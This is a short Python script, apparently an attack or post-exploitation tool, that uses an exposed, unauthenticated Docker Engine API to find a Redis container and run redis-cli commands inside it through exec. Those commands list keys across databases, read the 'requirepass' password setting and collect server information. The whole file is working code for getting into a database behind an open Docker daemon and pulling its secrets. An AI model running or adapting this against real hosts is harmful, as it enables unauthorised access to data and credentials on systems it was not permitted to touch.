#!/usr/bin/env python3
"""Redis dump via Docker API - create exec and read output"""
import os
import json, urllib.request, time

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")

def api(method, path, data=None):
    req = urllib.request.Request(f"{BASE}{path}", method=method)
    if data is not None:
        req.data = json.dumps(data).encode()
        req.add_header("Content-Type", "application/json")
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, timeout=15) as r:
                raw = r.read()
                try: return raw.decode("utf-8-sig")
                except: return raw
        except urllib.error.HTTPError as e:
            body = e.read()[:500]
            return f"HTTPERR {e.code}: {body}"
        except Exception as e:
            if attempt < 2: time.sleep(1)
            else: return f"ERROR: {e}"

# Find Redis container
containers = json.loads(api("GET", "/containers/json?all=true"))
redis_id = None
for c in containers:
    if "redis" in c["Image"].lower():
        redis_id = c["Id"]
        break

if not redis_id:
    print("NO_REDIS")
    exit()

print(f"Redis container: {redis_id[:12]}")

# Method: create a shell exec and pipe commands
def exec_cmd(container_id, cmd):
    create = json.loads(api("POST", f"/containers/{container_id}/exec", {
        "Cmd": cmd,
        "AttachStdout": True,
        "AttachStderr": True,
        "Tty": False
    }))
    eid = create.get("Id", "")
    if not eid:
        return f"NO_ID: {create}"

    start_data = json.dumps({"Detach": False, "Tty": False}).encode()
    req = urllib.request.Request(
        f"{BASE}/exec/{eid}/start",
        data=start_data,
        method="POST"
    )
    req.add_header("Content-Type", "application/json")
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            raw = r.read()
    except urllib.error.HTTPError as e:
        return f"START_ERR {e.code}: {e.read()[:300]}"
    except Exception as e:
        return f"EXEC_ERR: {e}"

    result = []
    while len(raw) > 8:
        stream_id = raw[0]
        payload_len = int.from_bytes(raw[4:8], 'big')
        payload = raw[8:8+payload_len]
        txt = payload.decode("utf-8", errors="replace")
        if stream_id == 0:
            result.append(f"[stdin] {txt}")
        elif stream_id == 1:
            result.append(txt)
        elif stream_id == 2:
            result.append(f"[stderr] {txt}")
        raw = raw[8+payload_len:]
    return "".join(result)

# Try non-interactive commands
cmds = [
    ["redis-cli", "-n", "0", "KEYS", "*"],
    ["redis-cli", "-n", "1", "KEYS", "*"],
    ["redis-cli", "-n", "2", "KEYS", "*"],
    ["redis-cli", "DBSIZE"],
    ["redis-cli", "CONFIG", "GET", "requirepass"],
    ["redis-cli", "INFO", "server"],
]

for cmd in cmds:
    out = exec_cmd(redis_id, cmd)
    print(f"\n> {' '.join(cmd)}")
    print(out[:500] if out else "(empty)")
